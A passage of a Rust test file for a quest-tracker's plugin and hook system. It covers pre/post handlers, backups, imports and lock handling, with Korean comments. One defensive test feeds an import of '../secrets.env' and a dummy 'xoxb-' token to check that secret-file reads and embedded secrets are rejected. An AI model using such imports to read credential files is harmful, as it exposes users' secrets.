    let q = crate::ops::quests::create_quest(
        &store,
        crate::models::CreateQuestRequest {
            quest_type_id: 1,
            title: "대상".into(),
            description: None,
            status_slug: "open".into(),
            urgency: Some(3),
            parent_quest_id: None,
        },
    )
    .await
    .unwrap();
    crate::ops::quests::change_status(
        &store,
        q.id,
        crate::models::ChangeStatusRequest {
            status_slug: "done".into(),
        },
    )
    .await
    .unwrap();
    assert!(store.drain_events(std::time::Duration::from_secs(20)));
    assert!(
        store.plugin_problems().is_empty(),
        "{:?}",
        store.plugin_problems()
    );
    let mut heard = said.0.lock().unwrap().clone();
    heard.sort();
    assert_eq!(heard, ["post done", "pre open", "wait done"]);
    store.events.clear_sink();
}

/// BUG-390: `pre` · `wait` 줄은 런타임 안에서 돈다 — 거기서 부른 `backup()` 도 실제로 백업을 만든다. 일반 줄도 그대로다.
#[tokio::test]
async fn backup_runs_from_every_kind_of_event_line() {
    for (label, when) in [
        ("pre", "pre = [\"quest.status_changed\"]"),
        ("wait", "post = [\"quest.status_changed\"]\n    wait = true"),
        ("post", "post = [\"quest.status_changed\"]"),
    ] {
        let home = fresh_tmp(&format!("bk-line-home-{label}"));
        let g = fresh_tmp(&format!("bk-line-{label}"));
        crate::repo::seed_guild_dir(&g).unwrap();
        let dir = plugins_dir(&g).join("keeper");
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(
            dir.join(MANIFEST),
            format!(
                "name = \"keeper\"\nscope = [\"cli\"]\nscripts = [\"main.rhai\"]\npermissions = [\"backup\"]\n\n[[handlers]]\n    {when}\n    call = \"keep\"\n"
            ),
        )
        .unwrap();
        std::fs::write(dir.join("main.rhai"), "fn keep(e) { backup() }").unwrap();
        let store = crate::Store::open(&g).await.unwrap();
        {
            let _guard = env_lock();
            unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
            consent::enable_auto_allow(&g).unwrap();
            let l = store.install_plugins_with(
                Scope::Cli,
                std::sync::Arc::new(runtime::DropDelivery),
                std::sync::Arc::new(super::guild::Stderr),
            );
            assert_eq!(l.active.len(), 1, "{:?}", l.errors);
            unsafe { std::env::remove_var("OPENGUILD_HOME") };
        }
        let q = crate::ops::quests::create_quest(
            &store,
            crate::models::CreateQuestRequest {
                quest_type_id: 1,
                title: "대상".into(),
                description: None,
                status_slug: "open".into(),
                urgency: Some(3),
                parent_quest_id: None,
            },
        )
        .await
        .unwrap();
        crate::ops::quests::change_status(
            &store,
            q.id,
            crate::models::ChangeStatusRequest {
                status_slug: "done".into(),
            },
        )
        .await
        .unwrap();
        assert!(store.drain_events(std::time::Duration::from_secs(20)));
        assert!(
            store.plugin_problems().is_empty(),
            "{label}: {:?}",
            store.plugin_problems()
        );
        let snaps = std::fs::read_dir(g.join(".guild/backups/snapshots"))
            .map(|d| d.count())
            .unwrap_or(0);
        assert_eq!(snaps, 1, "{label}: 백업이 안 만들어졌다");
        // 비동기 작업 안에서 버려도 패닉하지 않는다 — 플러그인을 다시 불러올 때와 같다.
        store.events.clear_sink();
    }
}

#[tokio::test]
async fn a_permitted_backup_runs_and_does_not_call_itself() {
    #[derive(Default)]
    struct Said(std::sync::Mutex<Vec<String>>);
    impl super::guild::Notifier for Said {
        fn notify(&self, plugin: &str, text: &str) -> Result<(), String> {
            self.0.lock().unwrap().push(format!("{plugin}: {text}"));
            Ok(())
        }
    }
    let home = fresh_tmp("bk-home");
    let g = fresh_tmp("bk");
    crate::repo::seed_guild_dir(&g).unwrap();
    let dir = plugins_dir(&g).join("keeper");
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(
        dir.join(MANIFEST),
        r#"
name        = "keeper"
scope       = ["cli"]
scripts     = ["main.rhai"]
permissions = ["backup", "notify"]

[[handlers]]
    id   = "완료되면 백업"
    post = ["quest.status_changed"]
    call = "on_status"
    [handlers.when]
        "change.to" = "done"

[[handlers]]
    id   = "백업 알림"
    post = ["backup.created"]
    call = "on_backup"
"#,
    )
    .unwrap();
    std::fs::write(
        dir.join("main.rhai"),
        r#"
        fn on_status(e) { backup() }
        fn on_backup(e) { notify("백업됨") }
        "#,
    )
    .unwrap();
    let store = crate::Store::open(&g).await.unwrap();
    let said = std::sync::Arc::new(Said::default());
    {
        let _guard = env_lock();
        unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
        consent::enable_auto_allow(&g).unwrap();
        let l = store.install_plugins_with(
            Scope::Cli,
            std::sync::Arc::new(runtime::DropDelivery),
            said.clone(),
        );
        assert_eq!(l.active.len(), 1, "{:?}", l.errors);
        unsafe { std::env::remove_var("OPENGUILD_HOME") };
    }
    let q = crate::ops::quests::create_quest(
        &store,
        crate::models::CreateQuestRequest {
            quest_type_id: 1,
            title: "완료할 것".into(),
            description: None,
            status_slug: "open".into(),
            urgency: Some(3),
            parent_quest_id: None,
        },
    )
    .await
    .unwrap();
    crate::ops::quests::change_status(
        &store,
        q.id,
        crate::models::ChangeStatusRequest {
            status_slug: "done".into(),
        },
    )
    .await
    .unwrap();
    assert!(store.drain_events(std::time::Duration::from_secs(20)));

    let snaps = std::fs::read_dir(g.join(".guild/backups/snapshots"))
        .map(|d| d.count())
        .unwrap_or(0);
    assert_eq!(snaps, 1, "백업이 안 만들어졌거나 여러 번 만들어졌다");
    // 자기가 만든 백업의 이벤트는 자기에게 안 온다 — 왔다면 알림이 남았을 것이다.
    assert!(
        said.0.lock().unwrap().is_empty(),
        "{:?}",
        said.0.lock().unwrap()
    );
    assert!(
        store.plugin_problems().is_empty(),
        "{:?}",
        store.plugin_problems()
    );

    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

/// 없는 권한 이름은 적재 때 거절한다.
#[test]
fn unknown_permission_names_are_rejected() {
    let e = parse(
        "name = \"t\"\nscope = [\"cli\"]\npermissions = [\"notify\", \"delete_everything\"]\n[[handlers]]\npost = [\"quest.created\"]\n[handlers.action.post]\nurl = \"https://x.test\"\n",
    )
    .unwrap_err();
    assert!(
        e.contains("delete_everything") && e.contains("notify, backup, query"),
        "{e}"
    );
}

// ── DEV-407: 바뀌기 전 단계 — 막기 · 값 바꾸기 · 기다리기 ──

/// 시험용 길드 하나 + 플러그인 하나(정의와 스크립트를 그대로 적는다).
async fn guild_with(label: &str, manifest: &str, script: &str) -> (PathBuf, PathBuf, crate::Store) {
    guild_with_delivery(
        label,
        manifest,
        script,
        std::sync::Arc::new(runtime::DropDelivery),
    )
    .await
}

async fn guild_with_delivery(
    label: &str,
    manifest: &str,
    script: &str,
    delivery: std::sync::Arc<dyn runtime::Delivery>,
) -> (PathBuf, PathBuf, crate::Store) {
    let home = fresh_tmp(&format!("{label}-home"));
    let g = fresh_tmp(label);
    crate::repo::seed_guild_dir(&g).unwrap();
    let dir = plugins_dir(&g).join("gate");
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(dir.join(MANIFEST), manifest).unwrap();
    if !script.is_empty() {
        std::fs::write(dir.join("main.rhai"), script).unwrap();
    }
    let store = crate::Store::open(&g).await.unwrap();
    {
        let _guard = env_lock();
        unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
        consent::enable_auto_allow(&g).unwrap();
        let l = store.install_plugins(Scope::Cli, delivery);
        unsafe { std::env::remove_var("OPENGUILD_HOME") };
        assert!(l.errors.is_empty(), "{:?}", l.errors);
        assert_eq!(l.active.len(), 1);
    }
    (g, home, store)
}

fn quest_req(title: &str) -> crate::models::CreateQuestRequest {
    crate::models::CreateQuestRequest {
        quest_type_id: 1,
        title: title.into(),
        description: None,
        status_slug: "open".into(),
        urgency: Some(3),
        parent_quest_id: None,
    }
}

/// **막기** — 조건이 안 맞으면 상태 변경이 그 이유와 함께 실패한다. 이유는 사용자에게 간다.
#[tokio::test]
async fn a_pre_handler_can_block_a_status_change_with_a_reason() {
    let (g, home, store) = guild_with(
        "gate-block",
        r#"
name    = "gate"
scope   = ["cli"]
scripts = ["main.rhai"]

[[handlers]]
    id   = "리뷰 확인"
    pre  = ["quest.status_changed"]
    with = ["subject"]
    call = "check"
    [handlers.when]
        "change.to" = "done"
"#,
        r#"fn check(e, q) {
             if !q.tags.contains("reviewed") { return "리뷰 태그가 필요합니다"; }
           }"#,
    )
    .await;

    let q = crate::ops::quests::create_quest(&store, quest_req("검토 필요"))
        .await
        .unwrap();
    let to_done = || crate::models::ChangeStatusRequest {
        status_slug: "done".into(),
    };
    let err = crate::ops::quests::change_status(&store, q.id, to_done())
        .await
        .unwrap_err()
        .to_string();
    assert!(err.contains("리뷰 태그가 필요합니다"), "{err}");
    // 정말로 안 바뀌었다.
    let still = crate::services::quests::fetch_by_id(&store.index_pool, q.id)
        .await
        .unwrap();
    assert_eq!(still.status_slug, "open");

    // 조건을 채우면 통과한다.
    crate::ops::quests::set_quest_tags(&store, q.id, vec!["reviewed".into()])
        .await
        .unwrap();
    crate::ops::quests::change_status(&store, q.id, to_done())
        .await
        .unwrap();
    let done = crate::services::quests::fetch_by_id(&store.index_pool, q.id)
        .await
        .unwrap();
    assert_eq!(done.status_slug, "done");

    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

/// **값 바꾸기** — 저장되기 전에 제목과 급함을 고친다. 댓글 본문도 같은 방식.
#[tokio::test]
async fn a_pre_handler_can_change_what_gets_saved() {
    let (g, home, store) = guild_with(
        "gate-edit",
        r#"
name    = "gate"
scope   = ["cli"]
scripts = ["main.rhai"]

[[handlers]]
    pre  = ["quest.created"]
    call = "tidy"

[[handlers]]
    pre  = ["comment.added"]
    call = "sign"
"#,
        r#"
        fn tidy(e) {
            if e.quest.title.contains("긴급") { return #{ title: "[긴급] " + e.quest.title, urgency: 1 }; }
        }
        fn sign(e) { #{ body: e.comment.body + "\n— 자동 서명" } }
        "#,
    )
    .await;

    let plain = crate::ops::quests::create_quest(&store, quest_req("보통 일"))
        .await
        .unwrap();
    assert_eq!(plain.title, "보통 일", "안 바꿔야 하는 것을 바꿨다");
    assert_eq!(plain.urgency, 3);

    let hot = crate::ops::quests::create_quest(&store, quest_req("긴급 점검"))
        .await
        .unwrap();
    assert_eq!(hot.title, "[긴급] 긴급 점검");
    assert_eq!(hot.urgency, 1);
    // 파일에도 그대로 들어갔다 — 캐시만 바뀐 것이 아니다.
    let file = crate::repo::quest::QuestFile::read(store.paths.quest_path(&hot.quest_id)).unwrap();
    assert_eq!(file.frontmatter.title, "[긴급] 긴급 점검");

    let c = crate::ops::comments::add_comment_entry(
        &store,
        &hot.quest_id,
        "kim".into(),
        "확인 바랍니다".into(),
        None,
        false,
    )
    .await
    .unwrap();
    assert_eq!(c.body, "확인 바랍니다\n— 자동 서명");

    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

/// DEV-498: 전 훅이 댓글을 **처음부터 접어 둔다** — 봇의 긴 로그 같은 것. 퀘스트 · 캠페인 댓글 모두.
#[tokio::test]
async fn a_pre_handler_can_fold_a_comment_from_the_start() {
    let (g, home, store) = guild_with(
        "gate-fold",
        r#"
name    = "fold"
scope   = ["cli"]
scripts = ["main.rhai"]

[[handlers]]
    pre  = ["comment.added"]
    call = "fold"
"#,
        r#"
        fn fold(e) {
            if e.comment.author == "bot" { return #{ folded: true, replies_folded: true }; }
        }
        "#,
    )
    .await;
    let q = crate::ops::quests::create_quest(&store, quest_req("접기"))
        .await
        .unwrap();
    let add = |author: &str| {
        crate::ops::comments::add_comment_entry(
            &store,
            &q.quest_id,
            author.into(),
            "로그".into(),
            None,
            false,
        )
    };
    let bot = add("bot").await.unwrap();
    assert!(bot.folded && bot.replies_folded);
    let kim = add("kim").await.unwrap();
    assert!(
        !kim.folded && !kim.replies_folded,
        "안 접어야 하는 것을 접었다"
    );
    // 파일에 남았다 — 다시 읽어도 접혀 있다.
    let listed = crate::ops::comments::list_comment_entries(&store, &q.quest_id).unwrap();
    assert!(listed.iter().find(|e| e.id == bot.id).unwrap().folded);

    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

/// **기다리기** — `wait` 를 적은 줄은 명령이 끝나기 전에 끝난다. 안 적으면 안 기다린다.
#[tokio::test]
async fn a_post_line_can_make_the_command_wait_for_it() {
    let (g, home, store) = guild_with(
        "gate-wait",
        r#"
name        = "gate"
scope       = ["cli"]
scripts     = ["main.rhai"]
permissions = ["notify"]

[[handlers]]
    id   = "기다리는 줄"
    post = ["quest.created"]
    call = "slow"
    wait = true
"#,
        r#"fn slow(e) { notify("끝났다: " + e.quest.id) }"#,
    )
    .await;

    // `drain` 을 부르기 **전에** 이미 끝나 있어야 한다.
    crate::ops::quests::create_quest(&store, quest_req("기다릴 것"))
        .await
        .unwrap();
    let problems = store.plugin_problems();
    assert!(problems.is_empty(), "{problems:?}");
    // 기다리는 줄이 이미 돌았으므로 남은 일이 없다 — 유예 0 으로도 끝난다.
    assert!(
        store.drain_events(std::time::Duration::from_millis(0)),
        "기다린다고 적었는데 명령이 끝난 뒤에도 남아 있다"
    );

    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

/// 스크립트가 던졌을 때 막을지는 정의가 정한다 — 기본은 그냥 진행.
#[tokio::test]
async fn a_throwing_pre_handler_only_blocks_when_told_to() {
    let manifest = |policy: &str| {
        format!(
            r#"
name    = "gate"
scope   = ["cli"]
scripts = ["main.rhai"]

[[handlers]]
    pre  = ["quest.created"]
    call = "boom"
    {policy}
"#
        )
    };
    // 기본 — 던져도 만들어진다.
    let (g1, h1, store1) =
        guild_with("gate-err", &manifest(""), r#"fn boom(e) { throw "터짐" }"#).await;
    assert!(
        crate::ops::quests::create_quest(&store1, quest_req("그래도 생김"))
            .await
            .is_ok()
    );
    assert_eq!(store1.plugin_problems().len(), 1);

    // `on_error = "block"` — 막는다.
    let (g2, h2, store2) = guild_with(
        "gate-err2",
        &manifest("on_error = \"block\""),
        r#"fn boom(e) { throw "터짐" }"#,
    )
    .await;
    let err = crate::ops::quests::create_quest(&store2, quest_req("막힘"))
        .await
        .unwrap_err()
        .to_string();
    assert!(err.contains("터짐"), "{err}");

    for d in [&g1, &h1, &g2, &h2] {
        let _ = std::fs::remove_dir_all(d);
    }
}

/// 단계에 안 맞는 칸은 적재 때 거절한다.
#[test]
fn wait_and_block_policies_belong_to_their_stage() {
    let e = parse(&format!(
        "{BASE}\n[[handlers]]\npre = [\"quest.created\"]\ncall = \"h\"\nwait = true\n"
    ))
    .unwrap_err();
    assert!(e.contains("wait"), "{e}");
    let e = parse(&format!(
        "{BASE}\n[[handlers]]\npost = [\"quest.created\"]\ncall = \"h\"\non_error = \"block\"\n"
    ))
    .unwrap_err();
    assert!(e.contains("pre"), "{e}");
    assert!(
        parse(&format!(
            "{BASE}\n[[handlers]]\npre = [\"quest.created\"]\ncall = \"h\"\non_timeout = \"block\"\ntimeout_ms = 1000\n"
        ))
        .is_ok()
    );
}

// ── DEV-408: 폴더 밖 스크립트 불러오기 ─────────────────────

/// 두 플러그인이 **같은 공통 파일**을 불러 쓴다. 폴더 밖이어도 되고, 목록은 화면에 보인다.
#[test]
fn two_plugins_can_share_a_file_from_outside_their_folders() {
    let _guard = env_lock();
    let home = fresh_tmp("imp-home");
    unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
    let g = fresh_tmp("imp");
    let shared = plugins_dir(&g).join("_공통");
    std::fs::create_dir_all(&shared).unwrap();
    std::fs::write(
        shared.join("fmt.rhai"),
        r#"fn head(q) { "[" + q.id + "] " + q.title }"#,
    )
    .unwrap();

    for name in ["one", "two"] {
        let dir = plugins_dir(&g).join(name);
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(
            dir.join(MANIFEST),
            format!(
                "name = \"{name}\"\nscope = [\"cli\"]\nscripts = [\"main.rhai\"]\n\n[actions.out.post]\nurl = \"https://x.test\"\n\n[[handlers]]\npost = [\"quest.created\"]\ncall = \"h\"\n"
            ),
        )
        .unwrap();
        std::fs::write(
            dir.join("main.rhai"),
            r#"import "../_공통/fmt.rhai" as fmt; fn h(e) { send("out", fmt::head(e.quest)) }"#,
        )
        .unwrap();
    }
    consent::enable_auto_allow(&g).unwrap();

    let l = load_all(&g);
    assert!(l.errors.is_empty(), "{:?}", l.errors);
    assert_eq!(l.active.len(), 2);
    for p in &l.active {
        assert_eq!(
            p.imports,
            vec!["../_공통/fmt.rhai"],
            "불러오는 파일이 안 보인다"
        );
        assert_eq!(
            view::view(p, true, Scope::Cli).imports,
            vec!["../_공통/fmt.rhai"]
        );
    }
    // 실제로 그 함수를 쓴다.
    let sc = l.active[0].compiled.as_deref().unwrap();
    let mut data = serde_json::Map::new();
    data.insert("quest".into(), json!({ "id": "DEV-1", "title": "훅" }));
    let ev = crate::events::Event {
        data,
        ..probe_event()
    };
    let got = sc.call_handler("h", &ev, &Default::default()).unwrap();
    assert_eq!(got[0].body, json!("[DEV-1] 훅"));

    unsafe { std::env::remove_var("OPENGUILD_HOME") };
    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

/// 없는 파일 · 변수 경로 · `.rhai` 가 아닌 것은 적재 때 걸린다.
#[test]
fn bad_imports_are_caught_at_load() {
    let _guard = env_lock();
    let home = fresh_tmp("imp2-home");
    unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
    let g = fresh_tmp("imp2");
    let dir = plugins_dir(&g).join("p");
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(
        dir.join(MANIFEST),
        "name = \"p\"\nscope = [\"cli\"]\nscripts = [\"main.rhai\"]\n\n[actions.out.post]\nurl = \"https://x.test\"\n\n[[handlers]]\npost = [\"quest.created\"]\ncall = \"h\"\n",
    )
    .unwrap();
    let cases = [
        (r#"import "없다.rhai" as x; fn h(e) { }"#, "없습니다"),
        (
            r#"let p = "x.rhai"; import p as x; fn h(e) { }"#,
            "글자 그대로",
        ),
        (r#"import "../secrets.env" as x; fn h(e) { }"#, ".rhai"),
    ];
    for (src, want) in cases {
        std::fs::write(dir.join("main.rhai"), src).unwrap();
        let l = load_all(&g);
        assert_eq!(l.errors.len(), 1, "{src} → {:?}", l.errors);
        assert!(l.errors[0].1.contains(want), "{src} → {:?}", l.errors);
    }
    // 불러온 파일 안의 비밀값도 막는다.
    std::fs::write(
        plugins_dir(&g).join("p/lib.rhai"),
        r#"fn k() { "xoxb-1234567890abcdef" }"#,
    )
    .unwrap();
    std::fs::write(
        dir.join("main.rhai"),
        r#"import "lib.rhai" as l; fn h(e) { }"#,
    )
    .unwrap();
    let l = load_all(&g);
    assert!(l.errors[0].1.contains("비밀값"), "{:?}", l.errors);

    unsafe { std::env::remove_var("OPENGUILD_HOME") };
    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

/// 폴더 밖 파일이 바뀌어도 **다시 묻지 않는다**(admin 결정) — 폴더 안 파일은 예전처럼 묻는다.
#[test]
fn changing_an_imported_file_outside_the_folder_does_not_ask_again() {
    let _guard = env_lock();
    let home = fresh_tmp("imp3-home");
    unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
    let g = fresh_tmp("imp3");
    let outside = fresh_tmp("imp3-lib");
    std::fs::write(outside.join("fmt.rhai"), r#"fn head(q) { "A" }"#).unwrap();
    let dir = plugins_dir(&g).join("p");
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(
        dir.join(MANIFEST),
        "name = \"p\"\nscope = [\"cli\"]\nscripts = [\"main.rhai\"]\n\n[actions.out.post]\nurl = \"https://x.test\"\n\n[[handlers]]\npost = [\"quest.created\"]\ncall = \"h\"\n",
    )
    .unwrap();
    // BUG-347: rhai 글자 안에서 `\` 는 이스케이프다 — 윈도우 경로(`C:\Users\…`)를 그대로 넣으면 `\U` 가
    // 깨진 이스케이프가 되어 컴파일이 안 된다. `/` 는 윈도우에서도 경로 구분자다.
    let import = format!(
        "import \"{}/fmt.rhai\" as fmt;",
        outside.display().to_string().replace('\\', "/")
    );
    std::fs::write(
        dir.join("main.rhai"),
        format!("{import} fn h(e) {{ send(\"out\", fmt::head(e)) }}"),
    )
    .unwrap();

    let l = load_all(&g);
    consent::grant(&g, &l.needs_consent[0]).unwrap();
    assert_eq!(load_all(&g).active.len(), 1);

    // 폴더 **밖** 파일을 고친다 — 그대로 돈다.
    std::fs::write(outside.join("fmt.rhai"), r#"fn head(q) { "B" }"#).unwrap();
    let after = load_all(&g);
    assert_eq!(
        after.active.len(),
        1,
        "폴더 밖 파일이 바뀌었다고 동의가 풀렸다"
    );
    // 바뀐 내용이 실제로 반영된다.
    let got = after.active[0]
        .compiled
        .as_deref()
        .unwrap()
        .call_handler("h", &probe_event(), &Default::default())
        .unwrap();
    assert_eq!(got[0].body, json!("B"));

    // 폴더 **안** 파일은 예전처럼 다시 묻는다.
    std::fs::write(
        dir.join("main.rhai"),
        format!("{import} fn h(e) {{ send(\"out\", \"직접\") }}"),
    )
    .unwrap();
    assert!(
        load_all(&g).active.is_empty(),
        "폴더 안이 바뀌었는데 안 물었다"
    );

    unsafe { std::env::remove_var("OPENGUILD_HOME") };
    for d in [&g, &outside, &home] {
        let _ = std::fs::remove_dir_all(d);
    }
}

// ── DEV-409: 스크립트 편의 함수 ─────────────────────────

/// 적재하면 그 플러그인은 **이 길드**의 이름을 본다 — 상태 슬러그가 사람 말로 나온다.
#[test]
fn a_loaded_plugin_sees_this_guilds_display_names() {
    let _guard = env_lock();
    let home = fresh_tmp("info-home");
    unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
    let g = fresh_tmp("info");
    std::fs::create_dir_all(g.join(".guild/statuses")).unwrap();
    std::fs::write(
        g.join(".guild/statuses/3-done.toml"),
        "sort_order = 3\nname_en = \"Done\"\nname_ko = \"완료\"\ncolor = \"#fff\"\n",
    )
    .unwrap();
    let dir = plugins_dir(&g).join("naming");
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(
        dir.join(MANIFEST),
        "name = \"naming\"\nscope = [\"cli\"]\nscripts = [\"main.rhai\"]\n\n\
         [actions.out.post]\nurl = \"https://x.test\"\n\n\
         [[handlers]]\npost = [\"quest.created\"]\ncall = \"h\"\n",
    )
    .unwrap();
    std::fs::write(
        dir.join("main.rhai"),
        r#"fn h(e) { send("out", #{ s: status_name("done", "ko"), g: guild_name(),
                                    u: link("quest", e.quest.id) }) }"#,
    )
    .unwrap();
    consent::enable_auto_allow(&g).unwrap();

    let l = load_all(&g);
    assert!(l.errors.is_empty(), "{:?}", l.errors);
    let sc = l.active[0].compiled.as_deref().unwrap();
    let mut data = serde_json::Map::new();
    data.insert("quest".into(), json!({ "id": "DEV-1", "title": "훅" }));
    let ev = crate::events::Event {
        data,
        ..probe_event()
    };
    let got = sc.call_handler("h", &ev, &Default::default()).unwrap();
    // 적재가 길드를 안 알려 주면 여기서 "done" 이 나온다.
    assert_eq!(got[0].body["s"], "완료");
    assert_eq!(got[0].body["g"], g.file_name().unwrap().to_str().unwrap());
    assert_eq!(got[0].body["u"], "/quests/DEV-1");

    unsafe { std::env::remove_var("OPENGUILD_HOME") };
    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

// ── BUG-339: 훅은 길드 잠금 안에서 돌지 않는다 ─────────────────────

/// 부른 순간 길드 잠금이 풀려 있었는지 — 잠금 파일을 **직접** 잡아 본다. 다른 프로세스(훅이 부른
/// `openguild`)가 보는 것과 같다. 받은 본문도 적어 둔다.
struct LockProbe {
    lock: PathBuf,
    seen: std::sync::Mutex<Vec<(String, bool, serde_json::Value)>>,
}
impl LockProbe {
    fn new(guild: &Path) -> std::sync::Arc<Self> {
        std::sync::Arc::new(Self {
            lock: guild.join(".guild/.lock"),
            seen: Default::default(),
        })
    }
    fn free(&self) -> bool {
        std::fs::OpenOptions::new()
            .read(true)
            .write(true)
            .create(true)
            .truncate(false)
            .open(&self.lock)
            .map(|f| f.try_lock().is_ok())
            .unwrap_or(false)
    }
    fn seen(&self) -> Vec<(String, bool, serde_json::Value)> {
        self.seen.lock().unwrap().clone()
    }
}
impl runtime::Delivery for LockProbe {
    fn deliver(
        &self,
        _p: &Plugin,
        _a: &Action,
        e: &crate::events::Event,
        b: &serde_json::Value,
        _v: &std::collections::BTreeMap<String, String>,
    ) -> Result<(), String> {
        let free = self.free();
        self.seen
            .lock()
            .unwrap()
            .push((e.name.to_string(), free, b.clone()));
        Ok(())
    }
}

/// 이 길드를 들여다보는 전달을 꽂는다 — 길드 경로가 먼저 있어야 해서 `guild_with` 를 두 번에 나눈다.
async fn guild_probed(
    label: &str,
    manifest: &str,
    script: &str,
) -> (PathBuf, PathBuf, crate::Store, std::sync::Arc<LockProbe>) {
    let (g, home, store) = guild_with(label, manifest, script).await;
    let probe = LockProbe::new(&g);
    {
        let _guard = env_lock();
        unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
        let l = store.install_plugins(Scope::Cli, probe.clone());
        unsafe { std::env::remove_var("OPENGUILD_HOME") };
        assert_eq!(l.active.len(), 1, "{:?}", l.errors);
    }
    (g, home, store, probe)
}

const OUT: &str = "[actions.out.post]\n    url = \"https://example.test/hook\"\n";

/// **기다리는 줄은 잠금이 풀린 뒤에 돈다** — 예전엔 잠금을 쥔 채 돌아서, 그 훅이 `openguild` 로 같은
/// 길드를 고치려 하면 자기 자신을 기다리다 시한에 잘렸다(실측 8초). 그래도 "명령은 그게 끝나야 끝난다"
/// 는 그대로여야 한다.
#[tokio::test]
async fn a_waiting_line_runs_after_the_guild_lock_is_released() {
    let manifest = format!(
        "name = \"gate\"\nscope = [\"cli\"]\nscripts = [\"main.rhai\"]\n{OUT}\n[[handlers]]\n    post = [\"quest.created\"]\n    call = \"h\"\n    wait = true\n"
    );
    let (g, home, store, probe) = guild_probed(
        "wait-unlocked",
        &manifest,
        r#"fn h(e) { send("out", e.quest.id) }"#,
    )
    .await;

    crate::ops::quests::create_quest(&store, quest_req("기다릴 것"))
        .await
        .unwrap();
    // 명령이 돌아왔을 때 이미 끝나 있다 — 기다리라고 적었으니까.
    let seen = probe.seen();
    assert_eq!(
        seen.len(),
        1,
        "기다리는 줄이 명령보다 늦게 돌았다: {seen:?}"
    );
    assert!(seen[0].1, "기다리는 줄이 길드 잠금을 쥔 채 돌았다");
    assert!(
        store.plugin_problems().is_empty(),
        "{:?}",
        store.plugin_problems()
    );

    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

/// **삭제의 `pre` 도 잠금 전에 묻는다** — 예전엔 삭제만 잠금을 쥔 채 물었다. 여전히 막을 수 있어야 한다.
#[tokio::test]
async fn a_delete_pre_is_asked_before_the_lock_and_can_still_block() {
    let manifest = format!(
        "name = \"gate\"\nscope = [\"cli\"]\nscripts = [\"main.rhai\"]\n{OUT}\n[[handlers]]\n    pre  = [\"quest.deleted\"]\n    call = \"gate\"\n"
    );
    let (g, home, store, probe) = guild_probed(
        "delete-pre-unlocked",
        &manifest,
        r#"fn gate(e) { send("out", e.quest.id); "지키는 퀘스트입니다" }"#,
    )
    .await;

    let q = crate::ops::quests::create_quest(&store, quest_req("지킬 것"))
        .await
        .unwrap();
    let err = crate::ops::quests::delete_quest(&store, q.id, &[])
        .await
        .unwrap_err()
        .to_string();
    assert!(err.contains("지키는 퀘스트입니다"), "{err}");
    let seen = probe.seen();
    assert_eq!(seen.len(), 1, "{seen:?}");
    assert!(seen[0].1, "삭제 pre 가 길드 잠금을 쥔 채 물었다");
    // 정말 안 지워졌다.
    assert!(
        crate::services::quests::fetch_by_id(&store.index_pool, q.id)
            .await
            .is_ok()
    );

    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

/// **캠페인 댓글도 `pre` 로 막힌다** — 예전엔 보기만 해서(`emit_pre`) 퀘스트 댓글만 막혔다.
#[tokio::test]
async fn a_campaign_comment_can_be_blocked_like_a_quest_comment() {
    let (g, home, store) = guild_with(
        "campaign-comment-pre",
        "name = \"gate\"\nscope = [\"cli\"]\nscripts = [\"main.rhai\"]\n\n[[handlers]]\n    pre  = [\"comment.added\"]\n    call = \"gate\"\n",
        r#"fn gate(e) { if e.comment.body.contains("금지") { return "금지어가 있습니다"; } }"#,
    )
    .await;

    let c = crate::ops::campaigns::create_campaign(
        &store,
        crate::models::CreateCampaignRequest {
            title: "캠페인".into(),
            description: None,
            started_at: None,
            ended_at: None,
        },
    )
    .await
    .unwrap();
    let slug = c.campaign_slug.clone();
    let err = crate::ops::campaign_comments::add_entry(
        &store,
        &slug,
        "admin".into(),
        "금지 단어".into(),
        None,
    )
    .await
    .unwrap_err()
    .to_string();
    assert!(err.contains("금지어가 있습니다"), "{err}");
    // 막히지 않을 것은 그대로 달린다.
    crate::ops::campaign_comments::add_entry(
        &store,
        &slug,
        "admin".into(),
        "괜찮은 글".into(),
        None,
    )
    .await
    .unwrap();
    let all = crate::ops::campaign_comments::list_entries(&store, &slug).unwrap();
    assert_eq!(all.len(), 1, "{all:?}");

    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

/// DEV-465: **대신 처리함** — `#{instead: ...}` 는 댓글을 남기지 않지만 막은 것과 다르게 `Instead` 로 끝난다
/// (받는 쪽이 오류가 아닌 안내로 보인다). 다른 칸을 함께 적어도 바꾸지 않는다.
#[tokio::test]
async fn a_pre_handler_can_handle_a_comment_instead() {
    let (g, home, store) = guild_with(
        "comment-instead",
        "name = \"cmd\"\nscope = [\"cli\"]\nscripts = [\"main.rhai\"]\n\n[[handlers]]\n    pre  = [\"comment.added\"]\n    call = \"cmd\"\n",
        r#"fn cmd(e) { if e.comment.body == "/session" { return #{ instead: "세션을 엽니다", body: "x" }; } }"#,
    )
    .await;

    let q = crate::ops::quests::create_quest(&store, quest_req("퀘스트"))
        .await
        .unwrap();
